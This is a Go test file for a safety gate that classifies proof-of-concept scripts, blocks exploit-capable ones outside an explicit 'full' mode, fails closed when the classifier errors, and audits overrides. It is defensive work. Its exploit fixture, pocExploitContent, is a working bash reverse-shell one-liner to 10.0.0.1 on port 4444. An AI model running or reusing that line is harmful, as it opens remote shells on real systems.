package safety

import (
	"context"
	"errors"
	"testing"
)

// pocClassifierFunc adapts a function to the POCClassifier interface.
type pocClassifierFunc func(ctx context.Context, path, content string) (POCClass, float64, error)

func (f pocClassifierFunc) Classify(ctx context.Context, path, content string) (POCClass, float64, error) {
	return f(ctx, path, content)
}

const (
	pocExploitContent = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
	pocBenignContent  = "target version 1.2.3 confirmed"
	pocValidContent   = "assert response.status == 200"
)

// TestPOCValidationModeBlocksExploitPOC asserts that an exploit-capable POC is
// classified as such and refused in validation mode without an override.
func TestPOCValidationModeBlocksExploitPOC(t *testing.T) {
	ctx := context.Background()
	auditor := &recordingAuditor{}
	gate := &POCGate{Auditor: auditor}

	class, err := gate.Admit(ctx, "exploit.sh", pocExploitContent, "validation", false)
	if class != POCExploit {
		t.Fatalf("class = %q, want %q", class, POCExploit)
	}
	if !errors.Is(err, ErrPOCBlocked) {
		t.Fatalf("error = %v, want ErrPOCBlocked", err)
	}

	entries := auditor.snapshot()
	if len(entries) != 1 {
		t.Fatalf("audit entries = %d, want 1", len(entries))
	}
	e := entries[0]
	if e.Outcome != "poc_blocked" {
		t.Fatalf("outcome = %q, want poc_blocked", e.Outcome)
	}
	if e.Class != string(POCExploit) {
		t.Fatalf("audit class = %q, want %q", e.Class, POCExploit)
	}
	if e.Command != "exploit.sh" {
		t.Fatalf("audit command = %q, want exploit.sh", e.Command)
	}
	if e.Reason != "validation" {
		t.Fatalf("audit reason = %q, want validation", e.Reason)
	}
	if e.Override {
		t.Fatal("audit override = true, want false")
	}
	if e.Confidence != 0.95 {
		t.Fatalf("audit confidence = %v, want 0.95", e.Confidence)
	}
}

// TestPOCUnknownDefaultsValidation asserts that unmarked content classifies as
// unknown, that unknown is runnable in both modes, and that validation mode
// admits it with a poc_allowed audit entry.
func TestPOCUnknownDefaultsValidation(t *testing.T) {
	ctx := context.Background()

	class, conf, err := ClassifyPOC(ctx, "notes.txt", pocBenignContent)
	if err != nil {
		t.Fatalf("ClassifyPOC error = %v, want nil", err)
	}
	if class != POCUnknown {
		t.Fatalf("class = %q, want %q", class, POCUnknown)
	}
	if conf != 0.5 {
		t.Fatalf("confidence = %v, want 0.5", conf)
	}

	if !Allowed(POCUnknown, "validation") {
		t.Fatal("Allowed(unknown, validation) = false, want true")
	}
	if !Allowed(POCUnknown, "full") {
		t.Fatal("Allowed(unknown, full) = false, want true")
	}

	auditor := &recordingAuditor{}
	gate := &POCGate{Auditor: auditor}
	got, err := gate.Admit(ctx, "notes.txt", pocBenignContent, "validation", false)
	if err != nil {
		t.Fatalf("Admit error = %v, want nil", err)
	}
	if got != POCUnknown {
		t.Fatalf("Admit class = %q, want %q", got, POCUnknown)
	}

	entries := auditor.snapshot()
	if len(entries) != 1 || entries[0].Outcome != "poc_allowed" {
		t.Fatalf("audit = %+v, want one poc_allowed entry", entries)
	}
}

// TestPOCFullModeNeedsExplicitConfig asserts that exploit-capable POCs are only
// admitted when the mode is explicitly "full"; an empty mode never authorizes
// them, even with an override.
func TestPOCFullModeNeedsExplicitConfig(t *testing.T) {
	ctx := context.Background()

	if !Allowed(POCExploit, "full") {
		t.Fatal("Allowed(exploit, full) = false, want true")
	}
	if Allowed(POCExploit, "") {
		t.Fatal(`Allowed(exploit, "") = true, want false`)
	}
	if Allowed(POCExploit, "validation") {
		t.Fatal("Allowed(exploit, validation) = true, want false")
	}

	blocked := &recordingAuditor{}
	gate := &POCGate{Auditor: blocked}
	class, err := gate.Admit(ctx, "poc.sh", pocExploitContent, "", false)
	if class != POCExploit || !errors.Is(err, ErrPOCBlocked) {
		t.Fatalf("Admit empty mode = (%q, %v), want (exploit, ErrPOCBlocked)", class, err)
	}

	// An override must never substitute for an explicit "full" mode.
	class, err = gate.Admit(ctx, "poc.sh", pocExploitContent, "", true)
	if class != POCExploit || !errors.Is(err, ErrPOCBlocked) {
		t.Fatalf("Admit empty mode with override = (%q, %v), want (exploit, ErrPOCBlocked)", class, err)
	}

	full := &recordingAuditor{}
	gate = &POCGate{Auditor: full}
	class, err = gate.Admit(ctx, "poc.sh", pocExploitContent, "full", false)
	if class != POCExploit || err != nil {
		t.Fatalf("Admit full mode = (%q, %v), want (exploit, nil)", class, err)
	}
}

// TestPOCClassifierFailureFailsClosed asserts that a classifier error yields an
// unknown class and a blocked verdict that an override cannot lift, audited as
// poc_classifier_error.
func TestPOCClassifierFailureFailsClosed(t *testing.T) {
	ctx := context.Background()
	cause := errors.New("classifier down")
	auditor := &recordingAuditor{}
	gate := &POCGate{
		Classifier: pocClassifierFunc(func(context.Context, string, string) (POCClass, float64, error) {
			return POCExploit, 0.99, cause
		}),
		Auditor: auditor,
	}

	class, err := gate.Admit(ctx, "poc.sh", "anything", "full", false)
	if class != POCUnknown {
		t.Fatalf("class = %q, want %q", class, POCUnknown)
	}
	if !errors.Is(err, ErrPOCBlocked) {
		t.Fatalf("error = %v, want ErrPOCBlocked", err)
	}
	if !errors.Is(err, cause) {
		t.Fatalf("error = %v, want it to wrap the classifier cause", err)
	}

	entries := auditor.snapshot()
	if len(entries) != 1 {
		t.Fatalf("audit entries = %d, want 1", len(entries))
	}
	if entries[0].Outcome != "poc_classifier_error" {
		t.Fatalf("outcome = %q, want poc_classifier_error", entries[0].Outcome)
	}
	if entries[0].Class != string(POCUnknown) {
		t.Fatalf("audit class = %q, want %q", entries[0].Class, POCUnknown)
	}

	// The override never lifts a classifier failure.
	class, err = gate.Admit(ctx, "poc.sh", "anything", "full", true)
	if class != POCUnknown || !errors.Is(err, ErrPOCBlocked) {
		t.Fatalf("override = (%q, %v), want (unknown, ErrPOCBlocked)", class, err)
	}
}

// TestPOCOverrideIsAudited covers the human override audit trail, the
// non-overridable classifier failure, and audit error propagation.
func TestPOCOverrideIsAudited(t *testing.T) {
	ctx := context.Background()

	t.Run("exploit override is allowed and audited", func(t *testing.T) {
		auditor := &recordingAuditor{}
		gate := &POCGate{Auditor: auditor}
		class, err := gate.Admit(ctx, "exploit.sh", pocExploitContent, "validation", true)
		if class != POCExploit || err != nil {
			t.Fatalf("Admit = (%q, %v), want (exploit, nil)", class, err)
		}
		entries := auditor.snapshot()
		if len(entries) != 1 {
			t.Fatalf("audit entries = %d, want 1", len(entries))
		}
		if entries[0].Outcome != "poc_override" || !entries[0].Override {
			t.Fatalf("audit entry = %+v, want outcome=poc_override override=true", entries[0])
		}
		if entries[0].Class != string(POCExploit) {
			t.Fatalf("audit class = %q, want %q", entries[0].Class, POCExploit)
		}
	})

	t.Run("classifier failure stays blocked with override", func(t *testing.T) {
		cause := errors.New("classifier down")
		gate := &POCGate{
			Classifier: pocClassifierFunc(func(context.Context, string, string) (POCClass, float64, error) {
				return POCUnknown, 0, cause
			}),
		}
		class, err := gate.Admit(ctx, "poc.sh", "anything", "validation", true)
		if class != POCUnknown || !errors.Is(err, ErrPOCBlocked) {
			t.Fatalf("Admit = (%q, %v), want (unknown, ErrPOCBlocked)", class, err)
		}
	})

	t.Run("audit error surfaces on allowed command", func(t *testing.T) {
		auditErr := errors.New("audit sink unavailable")
		gate := &POCGate{Auditor: &recordingAuditor{err: auditErr}}
		class, err := gate.Admit(ctx, "check.sh", pocValidContent, "validation", false)
		if class != POCValidation {
			t.Fatalf("class = %q, want %q", class, POCValidation)
		}
		if !errors.Is(err, auditErr) {
			t.Fatalf("error = %v, want the audit error", err)
		}
		if errors.Is(err, ErrPOCBlocked) {
			t.Fatalf("error = %v, want the audit error without ErrPOCBlocked", err)
		}
	})

	t.Run("audit error dropped on deny", func(t *testing.T) {
		auditErr := errors.New("audit sink unavailable")
		gate := &POCGate{Auditor: &recordingAuditor{err: auditErr}}
		_, err := gate.Admit(ctx, "exploit.sh", pocExploitContent, "validation", false)
		if !errors.Is(err, ErrPOCBlocked) {
			t.Fatalf("error = %v, want ErrPOCBlocked", err)
		}
		if errors.Is(err, auditErr) {
			t.Fatalf("error = %v, must not surface the audit error on a deny path", err)
		}
	})
}
